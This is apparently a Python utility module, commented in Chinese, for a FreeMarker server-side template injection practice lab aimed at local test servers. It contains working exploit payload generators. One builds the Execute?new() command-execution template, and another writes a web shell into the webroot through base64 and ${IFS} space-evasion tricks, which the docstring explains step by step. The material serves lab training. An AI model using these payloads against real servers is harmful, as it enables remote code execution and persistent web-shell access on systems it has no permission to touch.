"""FreeMarker SSTI 靶场公共工具，只用 Python 标准库。

发 HTTP 用 urllib，解析回显用正则，和仓库里其他靶场的 poc 同一个路子。
"""

import base64
import re
import urllib.error
import urllib.parse
import urllib.request

VULN = "http://127.0.0.1:19380"
FILTERED = "http://127.0.0.1:19381"
PATCHED = "http://127.0.0.1:19382"

FLAG_RE = re.compile(r"FLAG\{[^}]*\}")


def render(base, tpl, name="guest", timeout=20):
    """把 FTL 模板源码送进 /render，返回服务端回显的各个字段。

    关键点：我们控制的是模板源码本身，不是 ${name} 的数据值。
    所以传进去的就是完整的 FTL 片段，包含 ${...} 和 <#...> 指令。
    """
    url = base + "/render?" + urllib.parse.urlencode({"name": name, "template": tpl})
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            body = r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
    except OSError as e:
        body = "ERR: %s" % e
    return parse(body)


def parse(body):
    fields = {}
    for key in ("label", "mode", "name", "template"):
        m = re.search(r"^%s=([^\n]*)" % key, body, re.M)
        if m:
            fields[key] = m.group(1)
    i = body.find("\nrendered=")
    if i >= 0:
        fields["rendered"] = body[i + len("\nrendered="):].rstrip("\n")
    else:
        fields["rendered"] = ""
    fields["_raw"] = body
    return fields


def find_flag(text):
    m = FLAG_RE.search(text)
    return m.group(0) if m else None


def get(url, timeout=15):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except OSError as e:
        return 0, str(e)


# ---------- FTL payload 生成器 ----------

def exec_ftl(cmd_expr):
    """生成「?new 实例化 Execute 并调用」的 FTL。

    cmd_expr 是 FTL 字符串表达式，例如 '"cat /flag_l2"' 或 '"i" + "d"'。
    """
    return ('<#assign ex="freemarker.template.utility.Execute"?new()>'
            '${ex(%s)}' % cmd_expr)


def write_shell_ftl(content, path="/app/webroot/shell.ftl"):
    """生成把一段 FTL 内容写到 path 的 payload。

    Execute 底层是 Runtime.exec(String)，只按空白分词，不支持管道和重定向，
    所以整条命令要塞进一个字符串，并用 sh -c 执行。
    命令里的空格不能直接写（Java 会分词破坏），用 ${IFS%??} 代替——
    ${IFS} 默认是空格+tab+换行，echo 后跟换行会让 sh 语法错；
    ${IFS%??} 去掉后两个字符只剩空格，才是安全的。
    FTL 里 ${ 会被当插值先算掉，所以用 "$" + "{IFS%??}" 拼出字面量。

    但重定向符 > 后面绝对不能插 IFS：shell 解析重定向时不做变量展开后的
    重新分词，${IFS%??} 展开成的空格会被当成文件名的一部分，
    于是路径变成 " /app/webroot/shell.ftl"（带前导空格），报
    "cannot create ... Directory nonexistent"。所以 -d> 后直接接 path。
    """
    b64 = base64.b64encode(content.encode("utf-8")).decode("ascii")
    tag = '" + "$" + "{IFS%??}" + "'
    cmd = ('"sh -c echo' + tag + b64 + '|base64' + tag + '-d>' + path + '"')
    return exec_ftl(cmd)
